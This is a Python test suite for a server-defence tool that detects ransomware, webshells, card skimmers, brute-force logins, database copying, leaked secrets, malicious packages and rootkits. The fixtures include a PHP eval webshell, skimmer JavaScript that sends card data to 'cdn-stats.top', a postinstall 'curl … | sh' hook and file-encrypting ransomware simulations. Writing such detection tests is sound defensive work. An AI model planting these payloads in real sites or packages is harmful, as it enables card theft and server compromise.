"""Ransomware, website files, slow guessing, accounts, services, databases, slow connections, leaks, packages, rootkits, backups, second machine."""
import gzip
import json
import os
import random
import socket
import subprocess
import tempfile
import threading
import time
import unittest
import zipfile
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from unittest import mock

from guardian import backups, content, filewatch, leaks, netwatch, packages, parsers, rootkit, service_logs
from guardian.config import Config
from guardian.containers import Container, Docker
from guardian.engine import Engine
from guardian.events import Event
from guardian.firewall import NullFirewall
from guardian.remote import Remote
from guardian.store import Store

NOISE = random.Random(1).randbytes(6000)


def engine(**settings):
    return Engine(Config(**settings), Store(":memory:"), NullFirewall(), block_private=True, own=[])


def titles(e, kind):
    return [r["title"] for r in e.store.rows("SELECT title FROM events WHERE kind=?", kind)]


class FileTypes(unittest.TestCase):
    def test_encrypted_files_are_recognised(self):
        for name in ("a.txt", "a.docx.locked", "photo.jpg", "photo.jpg.crypt", "b.sql", "index.php.x7f", "c.pdf"):
            self.assertTrue(content.scrambled(name, NOISE[:4096]), name)
        self.assertTrue(content.scrambled("anything", b"Salted__" + NOISE[:200]))

    def test_healthy_files_are_not(self):
        good = {"a.txt": "سلام, naïve café\n".encode() * 40, "a.csv": "x;y\r\n".encode("utf-16") * 40, "p.jpg": b"\xff\xd8\xff" + NOISE,
                "p.jpg.part": b"\xff\xd8\xff" + NOISE, "d.docx": b"PK\x03\x04" + NOISE, "dump.sql.gz": gzip.compress(NOISE), "v.ts": b"G" + NOISE,
                "movie.mp4": NOISE, "noname": NOISE, "a.txt.gz": gzip.compress(b"x" * 900), "legacy.txt": "é à ü ".encode("latin-1") * 60}
        for name, data in good.items():
            self.assertFalse(content.scrambled(name, data), name)

    def test_code_an_attacker_leaves(self):
        bad = {"x.php": (b"<?php @eval($_POST['a']);", "webshell"),
               "pay.js": (b"var n=document.querySelector('[name=cardnumber]').value;fetch('https://cdn-stats.top/c?d='+n)", "skimmer"),
               "a.js": (b"var c={cc_number:f.cc_number.value,cvv:f.cvv.value};new Image().src=atob('aHR0cHM6')+JSON.stringify(c)", "skimmer"),
               "l.html": (b"<script>eval(atob('YWxlcnQoMSk='))</script>", "hidden-code"),
               "index.html": (b"<title>Hacked by x0r</title>", "defaced")}
        for name, (data, kind) in bad.items():
            found = content.suspicious("/var/www/" + name, data)
            self.assertEqual(found and found[0], kind, name)
        good = {"stripe.js": b"var card=el.cardNumber.value; fetch('https://api.stripe.com/v1/tokens',{body:card})",
                "own.js": b"var n=form.cardnumber.value; fetch('/api/pay',{method:'POST',body:n})",
                "blog.html": b"<title>Our shop</title><p>The site was hacked by a group in 2019</p><img src=//cdn.example.com/a.png>",
                "form.html": b"<input name=cardnumber><script src=https://cdn.example.com/a.js></script>"}
        for name, data in good.items():
            self.assertIsNone(content.suspicious("/var/www/" + name, data), name)

    def test_secrets(self):
        self.assertEqual(content.secrets_in(b"k='sk_live_" + b"a1" * 14 + b"'"), ["Stripe secret key"])
        self.assertEqual(content.secrets_in(b"pk_live_" + b"a1" * 14 + b" AIzaSyA1234567890"), [])
        self.assertIsNotNone(content.secret_file(b"APP_KEY=abc\nDB_PASSWORD=x\n"))
        self.assertIsNone(content.secret_file(b"<!DOCTYPE html>\nA_B=1\nC_D=2\n"))
        self.assertIsNone(content.secret_file(b"not found"))
        self.assertEqual(content.secret_file(gzip.compress(b"CREATE TABLE a (b int);")), "a database copy")
        self.assertIsNone(content.secret_file(b"\x1f\x8bbroken"))


@unittest.skipUnless(os.path.isdir("/proc/1") and os.geteuid() == 0, "needs Linux and root")
class Ransomware(unittest.TestCase):
    def setUp(self):
        self.folder = tempfile.TemporaryDirectory(dir="/dev/shm" if "container" in self._testMethodName else "/var/tmp")
        self.addCleanup(self.folder.cleanup)
        self.root = Path(self.folder.name, "files")
        self.root.mkdir()
        for n in range(60):
            (self.root / f"report{n}.txt").write_text("quarterly numbers\n" * 50)
        self.e = engine(protect_folders=[str(self.root)], web_roots=[], state_dir=self.folder.name)
        if "database" in self._testMethodName:
            self.e.store = Store(Path(self.folder.name, "guardian.db"))
        self.seen, self.stop = [], threading.Event()
        watcher = filewatch.FileWatch(self.e.cfg, self.e, self.seen.append, Docker(False))
        thread = threading.Thread(target=self.guard, args=(watcher,), daemon=True)
        thread.start()
        self.addCleanup(lambda: (self.stop.set(), thread.join(5)))
        self.wait(lambda: self.e.store.get("filewatch") or self.failed)
        if self.failed:
            self.skipTest(f"this machine cannot watch files: {self.failed}")

    failed = None

    def guard(self, watcher):
        try:
            watcher.run(self.stop)
        except OSError as exc:
            self.failed = exc

    def wait(self, condition, seconds=15):
        end = time.time() + seconds
        while not condition() and time.time() < end:
            time.sleep(0.02)
        return condition()

    def attack(self, *command):
        p = subprocess.Popen(command, cwd=self.root, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, start_new_session=True)
        self.addCleanup(lambda: (p.kill(), p.wait()))
        return p

    def state(self, p):
        return Path(f"/proc/{p.pid}/stat").read_text().rsplit(")", 1)[1].split()[0]

    def test_the_own_database_survives_other_programs(self):
        """The command line opens and closes the database all day. That must not take the journal away from the service."""
        path = self.e.store.path
        other = "import sqlite3,sys\nd=sqlite3.connect(sys.argv[1],timeout=9)\nd.execute(\"INSERT OR REPLACE INTO kv VALUES('x','1')\");d.commit()\nprint(d.execute(\"SELECT value FROM kv WHERE key='mine'\").fetchone())"
        for n in range(4):
            self.e.store.set("mine", n)
            self.assertEqual(subprocess.run(["python3", "-c", other, path], capture_output=True, text=True).stdout.strip(), f"('{n}',)")
            time.sleep(0.3)
        self.assertFalse(self.e.store.lost())

    def test_one_program_is_frozen_and_can_continue(self):
        p = self.attack("python3", "-c", "import os,time\nfor f in sorted(os.listdir('.')):\n open(f,'wb').write(os.urandom(900)); time.sleep(.03)")
        self.assertTrue(self.wait(lambda: self.seen))
        event = self.seen[0]
        self.assertEqual((event.kind, event.severity), ("ransomware", "critical"))
        self.assertIn("froze", event.detail["stopped"])
        self.assertTrue(self.wait(lambda: self.state(p) == "T"))
        saved = sum(f.read_bytes().startswith(b"quarterly") for f in self.root.iterdir())
        self.assertGreater(saved, 35)
        from guardian import responder
        self.assertEqual([a["type"] for a in event.action], ["kill", "resume"])
        self.assertIn("running again", responder.perform(event.action[1], self.e))
        self.assertTrue(self.wait(lambda: self.state(p) != "T"))

    def test_a_new_helper_for_every_file(self):
        p = self.attack("bash", "-c", "for f in *.txt; do head -c 900 /dev/urandom > $f.locked; rm $f; sleep .03; done")
        self.assertTrue(self.wait(lambda: self.seen))
        self.assertTrue(self.wait(lambda: self.state(p) == "T"), [s.detail for s in self.seen])
        self.assertGreater(len(list(self.root.glob("*.txt"))), 30)

    def test_inside_a_container(self):
        """A container sees the same files under another name."""
        p = self.attack("unshare", "-m", "bash", "-c", f"mount --bind {self.root} /mnt && cd /mnt && for f in *.txt; do head -c 900 /dev/urandom > $f; sleep .03; done")
        self.assertTrue(self.wait(lambda: self.seen))
        self.assertTrue(self.seen[0].detail["examples"][0].startswith(str(self.root)))
        self.assertTrue(self.wait(lambda: self.state(p) == "T"), [s.detail for s in self.seen])

    def test_ordinary_work_is_left_alone(self):
        p = self.attack("bash", "-c", "for f in *.txt; do gzip -k $f; cp $f copy-$f; echo more >> $f; done; tar czf all.tgz *.txt; mkdir b; cp *.gz b/")
        p.wait(20)
        time.sleep(1)
        self.assertEqual([s.kind for s in self.seen], [])


class WebsiteChanges(unittest.TestCase):
    def test_who_changed_it_decides(self):
        e, seen = engine(), []
        for user, severity in (("www-data", "medium"), ("deploy", "low")):
            w = filewatch.FileWatch(e.cfg, e, seen.append, Docker(False))
            with mock.patch.object(filewatch, "owner_of", return_value=user):
                w.site_change("/var/www/html/index.php", os.getpid(), b"<?php echo 1;")
            w._report_changes()
            self.assertTrue(w.changed)  # still waiting for a deploy to finish
            w.last_change -= 60
            w._report_changes()
            self.assertEqual((seen[-1].kind, seen[-1].severity), ("site-change", severity))

    def test_programs_in_upload_folders(self):
        e, seen = engine(), []
        w = filewatch.FileWatch(e.cfg, e, seen.append, Docker(False))
        with mock.patch.object(filewatch, "owner_of", return_value="www-data"):
            w.site_change("/var/www/html/uploads/a.php", os.getpid(), b"<?php echo 1;")
        self.assertEqual(seen[0].kind, "upload-code")


class Guessing(unittest.TestCase):
    def wrong(self, e, ip, user="root", n=1, ts=None):
        for _ in range(n):
            e.process(Event("ssh", "bruteforce", "SSH password guessing", "low", 20, ip, detail={"user": user}, guess="ssh", ts=ts or time.time()))

    def test_one_guess_every_hour(self):
        e = engine()
        for hour in range(11, 0, -1):
            self.wrong(e, "198.51.100.7", ts=time.time() - hour * 3600)
        self.assertEqual(e.firewall.blocked, {})
        self.wrong(e, "198.51.100.7")
        self.assertIn("198.51.100.7", e.firewall.blocked)

    def test_many_addresses_one_account(self):
        e = engine()
        e.guessing._ssh_passwords = True
        for n in range(1, 10):
            self.wrong(e, f"203.0.113.{n}", n=2)
        self.assertEqual(e.firewall.blocked, {})
        self.wrong(e, "198.51.100.10", n=2)
        self.assertEqual(len(e.firewall.blocked), 10)
        self.assertEqual(len(titles(e, "campaign")), 1)
        row = e.store.row("SELECT severity, action FROM incidents WHERE key LIKE 'host:campaign%'")
        self.assertEqual((row["severity"], json.loads(row["action"])["port"]), ("high", 22))
        self.wrong(e, "198.51.100.11")
        self.assertNotIn("198.51.100.11", e.firewall.blocked)  # one typo is allowed, even now

    def test_the_owner_is_not_locked_out(self):
        e = engine()
        e.process(parsers.parse_sshd("Accepted password for root from 192.0.2.50 port 5 ssh2")[0])
        for n in range(1, 13):
            self.wrong(e, f"203.0.113.{n}", n=2)
        self.wrong(e, "192.0.2.50", n=3)
        self.assertNotIn("192.0.2.50", e.firewall.blocked)
        self.assertEqual(titles(e, "guessed-login"), [])

    def test_login_during_a_campaign(self):
        e = engine()
        for n in range(1, 13):
            self.wrong(e, f"203.0.113.{n}", n=2)
        for method, count in (("publickey", 0), ("password", 1)):
            e.process(parsers.parse_sshd(f"Accepted {method} for root from 192.0.2.{50 + count} port 5 ssh2")[0])
            self.assertEqual(len(titles(e, "guessed-login")), count)

    def test_sshd_writes_several_lines_for_one_attempt(self):
        lines = ["Invalid user bob from 198.51.100.7 port 9", "Failed password for invalid user bob from 198.51.100.7 port 9 ssh2",
                 "Connection closed by invalid user bob 198.51.100.7 port 9 [preauth]"]
        self.assertEqual(sum(bool(parsers.parse_sshd(x)[0].guess) for x in lines), 1)

    def test_website_logins(self):
        e, log = engine(), parsers.AccessLog()

        def post(ip, status, path="/login"):
            for event in log.visit(ip, time.time(), "POST", path, status, "x", "", f"POST {path}"):
                e.process(event)

        for n in range(59):
            post(f"203.0.113.{n}", 401)
            post(f"203.0.113.{n}", 401)
        self.assertEqual(titles(e, "campaign"), [])
        for _ in range(3):
            post("198.51.100.1", 401)
        self.assertEqual(len(titles(e, "campaign")), 1)
        self.assertEqual(list(e.firewall.blocked), ["198.51.100.1"])

        for _ in range(12):
            post("192.0.2.9", 200, "/wp-login.php")
        post("192.0.2.9", 302, "/wp-login.php")
        self.assertEqual(titles(e, "guessed-login"), ["A website login worked after 12 wrong passwords"])
        post("192.0.2.10", 401)
        post("192.0.2.10", 200)
        self.assertEqual(len(titles(e, "guessed-login")), 1)

    def test_walking_through_records(self):
        log, seen = parsers.AccessLog(), []
        for n in range(130):
            seen += log.visit("198.51.100.7", time.time(), "GET", f"/api/orders/{n}", 200, "x", "", "GET")
            seen += log.visit("198.51.100.8", time.time(), "GET", f"/product/{n}", 200, "x", "", "GET")
            seen += log.visit("198.51.100.9", time.time(), "GET", f"/api/orders/{n % 5}", 200, "x", "", "GET")
        self.assertEqual([(s.kind, s.ip) for s in seen], [("walking", "198.51.100.7")])


class Accounts(unittest.TestCase):
    def say(self, e, user, ip, ok, role=""):
        for event in service_logs.parse_app_login(json.dumps({"user": user, "ip": ip, "ok": ok, "role": role})):
            e.process(event)

    def test_stolen_account(self):
        e = engine()
        self.say(e, "ali@example.com", "192.0.2.1", True)
        for _ in range(4):
            self.say(e, "ali@example.com", "198.51.100.7", False)
        self.say(e, "ali@example.com", "198.51.100.7", True)
        self.assertEqual(len(titles(e, "account-theft")), 1)
        stored = json.dumps([dict(r) for r in e.store.rows("SELECT * FROM events")] + [dict(r) for r in e.store.rows("SELECT * FROM guesses")])
        self.assertNotIn("ali@example.com", stored)

    def test_ordinary_customers(self):
        e = engine()
        for ip in ("192.0.2.1", "192.0.2.77", "198.51.100.3"):  # home, home after a restart, holiday
            self.say(e, "ali@example.com", ip, False)
            self.say(e, "ali@example.com", ip, True)
        self.assertEqual([r["kind"] for r in e.store.rows("SELECT DISTINCT kind FROM events")], ["guess"])

    def test_many_addresses_guess_until_one_gets_in(self):
        e = engine()
        self.say(e, "ali", "192.0.2.1", True)
        for n in range(5):
            self.say(e, "ali", f"203.0.113.{n + 1}", False)
        self.say(e, "ali", "198.51.100.7", True)
        self.assertEqual(len(titles(e, "account-theft")), 1)

    def test_admin_from_a_new_place(self):
        e = engine()
        self.say(e, "boss", "192.0.2.1", True, "admin")
        self.assertEqual(titles(e, "admin-login"), [])
        self.say(e, "boss", "198.51.100.3", True, "admin")
        self.assertEqual(len(titles(e, "admin-login")), 1)

    def test_stolen_password_lists(self):
        e = engine()
        for n in range(9):
            self.say(e, f"user{n}", "198.51.100.7", False)
        self.assertIn("198.51.100.7", e.firewall.blocked)
        self.assertEqual(len(titles(e, "stuffing")), 1)

    def test_wordpress_admin_area(self):
        e, log = engine(), parsers.AccessLog()
        for ip, path, status in (("192.0.2.1", "/wp-admin/", 200), ("198.51.100.3", "/wp-admin/", 302), ("198.51.100.3", "/wp-admin/admin-ajax.php", 200),
                                 ("198.51.100.3", "/wp-admin/", 200)):
            for event in log.visit(ip, time.time(), "GET", path, status, "x", "", "GET"):
                e.process(event)
        self.assertEqual(len(titles(e, "admin-login")), 1)

    def test_broken_lines(self):
        for line in ("", "[]", "5", '{"user":"a","ip":"x","ok":true}', '{"user":"a","ip":"1.2.3.4","ok":"yes"}', '{"ip":"1.2.3.4","ok":true}'):
            self.assertEqual(service_logs.parse_app_login(line), [])


class ServiceLogs(unittest.TestCase):
    def test_failed_logins(self):
        lines = {
            "warning: unknown[1.2.3.4]: SASL LOGIN authentication failed: UGFzc3dvcmQ6": "mail",
            "warning: host.example.com[1.2.3.4]: SASL PLAIN authentication failed: x, sasl_username=a@b.c": "mail",
            "imap-login: Disconnected (auth failed, 3 attempts in 6 secs): user=<bob>, method=PLAIN, rip=1.2.3.4, lip=5.6.7.8, TLS, session=<x>": "mail",
            "imap-login: Login aborted: Connection closed (auth failed, 1 attempts in 2 secs) (auth_failed): user=<bob>, method=PLAIN, rip=1.2.3.4, lip=5.6.7.8": "mail",
            "2026-12-24 20:00:00 plain_login authenticator failed for (me) [1.2.3.4]: 535 Incorrect authentication data (set_id=bob)": "mail",
            '[pid 3] [bob] FAIL LOGIN: Client "::ffff:1.2.3.4"': "ftp",
            "host.example (1.2.3.4[1.2.3.4]) - USER bob (Login failed): Incorrect password": "ftp",
            "(?@1.2.3.4) [WARNING] Authentication failed for user [bob]": "ftp"}
        for line, service in lines.items():
            found = service_logs.parse_service(line)
            self.assertEqual([(f.guess, f.ip) for f in found], [(service, "1.2.3.4")], line)
        self.assertEqual(len(service_logs.MailCounter().file_line('Thu Dec 24 20:00:00 2026 [pid 3] [bob] FAIL LOGIN: Client "::ffff:1.2.3.4"')), 1)

    def test_nobody_can_be_framed(self):
        for line in (
            "imap-login: Disconnected (auth failed, 3 attempts in 6 secs): user=<x>, rip=8.8.8.8, lip=1.1.1.1>, method=PLAIN, rip=1.2.3.4, lip=5.6.7.8, session=<x>",
            "2026-12-24 20:00:00 login authenticator failed for ([8.8.8.8]) [1.2.3.4]: 535 Incorrect authentication data (set_id=x)",
            "2026-12-24 20:00:00 login authenticator failed for (me) [1.2.3.4]: 535 Incorrect authentication data (set_id=[8.8.8.8]: 535 Incorrect authentication data (set_id=y))",
            '[pid 3] [x] FAIL LOGIN: Client "8.8.8.8"] FAIL LOGIN: Client "1.2.3.4"',
            "h (1.2.3.4[1.2.3.4]) - USER x (8.8.8.8[8.8.8.8]) - USER y (Login failed): no"):
            self.assertEqual({f.ip for f in service_logs.parse_service(line)} - {"1.2.3.4"}, set(), line)

    def test_sent_mail_is_counted(self):
        counter = service_logs.MailCounter()
        counter.line("4ABC123DEF: to=<a@b.c>, relay=mx.b.c[9.9.9.9]:25, delay=1, delays=0/0/0/1, dsn=2.0.0, status=sent (250 OK)")
        counter.line("4ABC123DEF: to=<root@localhost>, relay=local, delay=1, delays=0/0/0/1, dsn=2.0.0, status=sent (delivered to mailbox)")
        self.assertEqual((counter.take(), counter.take()), (1, 0))


class Databases(unittest.TestCase):
    def setUp(self):
        self.e, self.seen = engine(), []
        self.e.store.set("exposed", [5432])
        self.watch = netwatch.DatabaseWatch(self.e.cfg, self.e, self.seen.append)

    def traffic(self, seen, out=None):
        self.e.firewall.traffic = (seen, out or {})
        self.watch.check()
        return [(s.kind, s.ip) for s in self.seen]

    def test_log_formats(self):
        read = service_logs.database_failure
        pg = '2026-12-24 20:00:00.000 UTC [123] %sFATAL:  password authentication failed for user "bob"'
        self.assertEqual(read("PostgreSQL", pg % ""), ("bob", None))
        self.assertEqual(read("PostgreSQL", pg % "1.2.3.4(5000) "), ("bob", "1.2.3.4"))
        self.assertEqual(read("PostgreSQL", pg % "user=8.8.8.8,db=x,client=1.2.3.4 "), ("bob", "1.2.3.4"))
        self.assertEqual(read("MySQL", "Access denied for user 'root'@'1.2.3.4' (using password: YES)"), ("root", "1.2.3.4"))
        self.assertEqual(read("MongoDB", json.dumps({"c": "ACCESS", "msg": "Authentication failed", "attr": {"principalName": "a", "remote": "1.2.3.4:55"}})),
                         ("a", "1.2.3.4"))
        self.assertIsNone(read("PostgreSQL", "LOG:  connection received"))

    def test_guessing_is_blocked_only_when_the_address_really_connected(self):
        parse = self.watch.reader("PostgreSQL")
        for _ in range(12):
            parse('1.2.3.4(5000) FATAL:  password authentication failed for user "a"')
            parse('8.8.8.8(5000) FATAL:  password authentication failed for user "a"')
        self.assertEqual(self.traffic({"1.2.3.4": 12}), [("db-guess", "1.2.3.4")])

    def test_log_without_addresses(self):
        parse = self.watch.reader("PostgreSQL", service_logs.unwrap_docker)
        for _ in range(12):
            parse(json.dumps({"log": '2026 UTC [1] FATAL:  password authentication failed for user "a"\n'}))
        self.assertEqual(self.traffic({"1.2.3.4": 12, "5.6.7.8": 1}), [("db-guess", "1.2.3.4")])

    def test_guessing_from_inside(self):
        parse = self.watch.reader("MySQL")
        for _ in range(12):
            parse("Access denied for user 'app'@'172.18.0.4' (using password: YES)")
        self.assertEqual(self.traffic({}), [("db-inside", None)])

    def test_databases_that_log_nothing(self):
        self.assertEqual(self.traffic({"1.2.3.4": 60, "5.6.7.8": 60}, {"1.2.3.4": 9000, "5.6.7.8": 9_000_000}), [("db-guess", "1.2.3.4")])

    def test_copying(self):
        self.assertEqual(self.traffic({"1.2.3.4": 1}, {"1.2.3.4": 40_000_000}), [])
        self.assertEqual(self.traffic({"1.2.3.4": 1}, {"1.2.3.4": 60_000_000}), [("db-copy", "1.2.3.4")])
        self.assertEqual((self.seen[0].severity, self.seen[0].score), ("critical", 100))
        self.e.store.set("database_visitors", {"5.6.7.8": time.time() - 5 * 86400})
        self.assertEqual(len(self.traffic({}, {"5.6.7.8": 150_000_000})), 1)
        self.traffic({}, {"5.6.7.8": 900_000_000})
        self.assertEqual((self.seen[1].severity, self.seen[1].score), ("high", 0))  # your own office is not cut off


class SlowConnections(unittest.TestCase):
    def test_reading_the_list(self):
        text = "0      512     172.17.0.2:80     1.2.3.4:5000  cubic wscale:7,7 bytes_sent:44 bytes_acked:40 bytes_received:200\n" \
               "0      0     [::ffff:10.0.0.1]:443     [::ffff:9.9.9.9]:6000 cubic\n"
        self.assertEqual(netwatch.read_connections(text), [(80, "1.2.3.4", 5000, 512, {"bytes_sent": 44, "bytes_acked": 40, "bytes_received": 200}),
                                                           (443, "9.9.9.9", 6000, 0, {})])

    def run_checks(self, listing, times=5):
        e, seen = engine(), []
        s = netwatch.SlowConnections(e.cfg, e, seen.append, Docker(False))
        with mock.patch.object(s, "cut"):
            for n in range(times):
                s.check(listing(n) if callable(listing) else listing)
        return [(x.kind, x.ip) for x in seen]

    def test_unfinished_requests(self):
        many = [("server", (80, "1.2.3.4", 5000 + n, 0, {"bytes_received": 200})) for n in range(40)]
        self.assertEqual(self.run_checks(many), [("slow-connections", "1.2.3.4")])
        self.assertEqual(self.run_checks(many, 2), [])

    def test_answers_never_read(self):
        many = [("server", (443, "1.2.3.4", 5000 + n, 90000, {"bytes_sent": 99999, "bytes_acked": 9000})) for n in range(40)]
        self.assertEqual(self.run_checks(many), [("slow-connections", "1.2.3.4")])

    def test_ordinary_visitors(self):
        idle = [("server", (80, "1.2.3.4", 5000 + n, 0, {"bytes_sent": 5000, "bytes_acked": 5000})) for n in range(200)]
        self.assertEqual(self.run_checks(idle), [])
        self.assertEqual(self.run_checks(lambda n: [("server", (80, "1.2.3.4", 5000 + n * 100 + k, 0, {})) for k in range(90)]), [])
        self.assertEqual(self.run_checks(lambda n: [("server", (80, "1.2.3.4", 5000 + k, 9000, {"bytes_sent": 10**6, "bytes_acked": 10**5 * (n + 1)})) for k in range(90)]), [])

    def test_many_addresses_a_few_each(self):
        many = [("server", (80, f"1.2.{n % 60}.9", 5000 + n, 0, {})) for n in range(420)]
        self.assertEqual(len(self.run_checks(many)), 61)


class Site(BaseHTTPRequestHandler):
    files: dict = {}
    seen: list = []

    def log_message(self, *args):
        pass

    def do_GET(self):
        Site.seen.append((self.path, self.headers["User-Agent"]))
        body = Site.files.get(self.path, Site.files.get("*"))
        self.send_response(200 if body is not None else 404)
        self.send_header("content-length", str(len(body or b"")))
        self.end_headers()
        self.wfile.write(body or b"")


class Leaked(unittest.TestCase):
    def setUp(self):
        self.server = ThreadingHTTPServer(("127.0.0.1", 0), Site)
        threading.Thread(target=self.server.serve_forever, daemon=True).start()
        self.addCleanup(lambda: (self.server.shutdown(), self.server.server_close()))
        self.folder = tempfile.TemporaryDirectory()
        self.addCleanup(self.folder.cleanup)
        Site.files, Site.seen = {}, []
        self.seen, self.log = [], parsers.AccessLog()
        self.cfg = Config(websites=[f"http://shop.example:{self.server.server_port}"], web_roots=[self.folder.name])
        self.leaks = leaks.Leaks(self.cfg, Store(":memory:"), self.seen.append, Docker(False), self.log)
        real = self.leaks._answers
        self.leaks._answers = lambda port: port == self.server.server_port and real(port)

    def test_files_visitors_can_download(self):
        self.assertIn("nothing found on 1 website", self.leaks.scan())
        Site.files = {"/.env": b"APP_ENV=prod\nDB_PASSWORD=hunter2\n", "/old/customers.sql.gz": gzip.compress(b"CREATE TABLE x" * 50)}
        Path(self.folder.name, "html/old").mkdir(parents=True)
        Path(self.folder.name, "html/old/customers.sql.gz").write_bytes(Site.files["/old/customers.sql.gz"])
        self.assertIn("2 secrets", self.leaks.scan())
        self.leaks.scan()
        self.assertEqual(len(self.seen), 2)
        self.assertNotIn("hunter2", json.dumps([s.detail for s in self.seen]))

    def test_pages_that_answer_everything_with_200(self):
        Site.files = {"*": b"<!doctype html><title>App</title><script>A_B=1\nC_D=2\n</script>"}
        self.leaks.scan()
        self.assertEqual(self.seen, [])

    def test_keys_in_scripts(self):
        Site.files = {"/": b"<html><script src=/app.js></script><script src=https://cdn.example.com/x.js></script>", "/app.js": b"const k='sk_live_" + b"a1" * 14 + b"'"}
        self.leaks.scan()
        self.assertEqual([s.title for s in self.seen], ["A secret key is visible in your website: Stripe secret key"])

    def test_somebody_downloaded_it(self):
        Site.files = {"/.env": b"APP_ENV=prod\nDB_PASSWORD=hunter2\n"}
        for path in ("/.env", "/.env.nothere"):
            self.log.visit("198.51.100.7", time.time(), "GET", path, 200, "x", "", "GET")
        self.leaks.check_downloads()
        self.assertEqual([(s.kind, s.detail["downloaded_by"]) for s in self.seen], [("leak", ["198.51.100.7"])])
        self.assertEqual(self.log.visit("127.0.0.1", time.time(), "GET", "/.env", 200, self.leaks.agent, "", "GET"), [])
        self.assertEqual(len(self.log.secret_hits), 0)

    def test_new_scripts_and_defacement(self):
        Site.files = {"/": b"<html><script src='https://js.stripe.com/v3'></script>"}
        self.leaks.check_pages()
        self.leaks.check_pages()
        self.assertEqual(self.seen, [])
        Site.files["/"] += b"<script async src=//cdn-stats.top/a.js></script>"
        self.leaks.check_pages()
        self.leaks.check_pages()
        self.assertEqual([(s.kind, s.detail["new_script_from"]) for s in self.seen], [("new-script", ["cdn-stats.top"])])
        Site.files["/"] = b"<html><title>HACKED BY nobody</title>"
        self.leaks.check_pages()
        self.leaks.check_pages()
        self.assertEqual(self.seen[-1].kind, "defaced")
        self.assertEqual(len(self.seen), 2)


class Packages(unittest.TestCase):
    def test_lock_files(self):
        npm = {"packages": {"": {"version": "1.0.0"}, "node_modules/evil": {"version": "1.2.3"}, "node_modules/@a/b/node_modules/c": {"version": "2.0.0"}}}
        for name, text, wanted in (
            ("package-lock.json", json.dumps(npm), {("npm", "evil", "1.2.3"), ("npm", "c", "2.0.0")}),
            ("package-lock.json", json.dumps({"dependencies": {"x": {"version": "1.0.0", "dependencies": {"y": {"version": "2.0.0"}}}}}), {("npm", "x", "1.0.0"), ("npm", "y", "2.0.0")}),
            ("yarn.lock", '"@a/b@^1.0.0", "@a/b@^1.1.0":\n  version "1.1.2"\n\nevil@~1:\n  version "1.2.3"\n', {("npm", "@a/b", "1.1.2"), ("npm", "evil", "1.2.3")}),
            ("pnpm-lock.yaml", "packages:\n\n  '@a/b@1.1.2':\n    resolution: {}\n  evil@1.2.3:\n    resolution: {}\n", {("npm", "@a/b", "1.1.2"), ("npm", "evil", "1.2.3")}),
            ("requirements.txt", "# c\nFlask==2.0.1\nevil_pkg[x]==1.0 ; python_version>'3'\n", {("PyPI", "Flask", "2.0.1"), ("PyPI", "evil_pkg", "1.0")}),
            ("poetry.lock", '[[package]]\nname = "evil"\nversion = "1.0"\n', {("PyPI", "evil", "1.0")}),
            ("Pipfile.lock", '{"default": {"evil": {"version": "==1.0"}}}', {("PyPI", "evil", "1.0")}),
            ("package-lock.json", "[1]", set()), ("Pipfile.lock", "{", set())):
            self.assertEqual(packages.read_lock(name, text), wanted, name)

    def test_the_list_and_the_search(self):
        with tempfile.TemporaryDirectory() as folder:
            source, site = Path(folder, "osv"), Path(folder, "www/app")

            def record(number, eco, name, **affected):
                return {"id": number, "affected": [{"package": {"ecosystem": eco, "name": name}, **affected}]}

            everything = {"ranges": [{"type": "SEMVER", "events": [{"introduced": "0"}]}]}
            for eco, records in (("npm", [record("MAL-1", "npm", "evil", **everything), record("MAL-2", "npm", "hijacked", versions=["1.2.3"]), record("GHSA-1", "npm", "safe", **everything)]),
                                 ("PyPI", [record("MAL-3", "PyPI", "Evil_Pkg", **everything)])):
                (source / eco).mkdir(parents=True)
                with zipfile.ZipFile(source / eco / "all.zip", "w") as z:
                    for r in records:
                        z.writestr(f"{r['id']}.json", json.dumps(r))
                (source / eco / "modified_id.csv").write_text("".join(f"2026-01-0{n + 1}T00:00:00Z,{r['id']}\n" for n, r in enumerate(records)))
            path = str(Path(folder, "packages.db"))
            with mock.patch.object(packages, "SOURCE", source.as_uri()):
                self.assertIn("3 malicious packages", packages.update(path))
                (source / "npm" / "modified_id.csv").write_text("2026-02-01T00:00:00Z,MAL-4\n2026-01-01T00:00:00Z,MAL-1\n")
                (source / "npm" / "MAL-4.json").write_text(json.dumps(record("MAL-4", "npm", "brandnew", **everything)))
                (source / "npm" / "all.zip").unlink()
                self.assertIn("4 malicious packages known, 1 records", packages.update(path))
            for name, version, extra in (("evil", "9.9.9", {}), ("hijacked", "1.2.4", {}), ("brandnew", "1.0.0", {}),
                                         ("odd", "1.0.0", {"scripts": {"postinstall": "curl -s https://x.example/a | sh"}}), ("fine", "1.0.0", {"scripts": {"postinstall": "node-gyp rebuild"}})):
                (site / "node_modules" / name).mkdir(parents=True)
                (site / "node_modules" / name / "package.json").write_text(json.dumps({"name": name, "version": version, **extra}))
            (site / "requirements.txt").write_text("evil-pkg==1.0\nflask==3.0\n")
            store, seen = Store(":memory:"), []
            store.set("packages_updated", time.time())
            cfg = Config(web_roots=[str(site)], state_dir=folder, docker=False)
            with mock.patch.object(packages.os.path, "isdir", lambda p: p == str(site)):
                result = packages.scan(cfg, store, seen.append)
                packages.scan(cfg, store, seen.append)
        self.assertIn("4 dangerous packages", result)
        self.assertEqual(sorted(s.title for s in seen), ["Malicious package installed: brandnew 1.0.0", "Malicious package installed: evil 9.9.9",
                                                         "Malicious package installed: evil-pkg 1.0", "Package odd runs a suspicious command when it is installed"])


@unittest.skipUnless(os.path.isdir("/proc/1"), "needs Linux")
class Rootkits(unittest.TestCase):
    def test_a_healthy_system(self):
        self.assertEqual(rootkit.hidden_programs(), [])
        self.assertEqual(rootkit.hidden_modules(), [])

    def test_things_that_hide(self):
        p = subprocess.Popen(["sleep", "30"])
        self.addCleanup(lambda: (p.kill(), p.wait()))
        real = os.listdir
        with mock.patch.object(rootkit.os, "listdir", lambda path: [n for n in real(path) if n != str(p.pid)]):
            self.assertEqual(rootkit.hidden_programs(), [p.pid])
        with socket.create_server(("127.0.0.1", 0)) as s:
            port, listed = s.getsockname()[1], rootkit._listening
            self.assertEqual(rootkit.hidden_ports(), [])
            with mock.patch.object(rootkit, "_listening", lambda: listed() - {port}):
                self.assertEqual(rootkit.hidden_ports(), [port])

    def test_a_program_behind_an_empty_folder(self):
        text = "20 1 0:5 / /proc rw - proc proc rw\n99 20 0:9 / /proc/4242 rw - tmpfs tmpfs rw\n98 20 0:9 / /proc/sys/fs/binfmt_misc rw - x x rw\n"
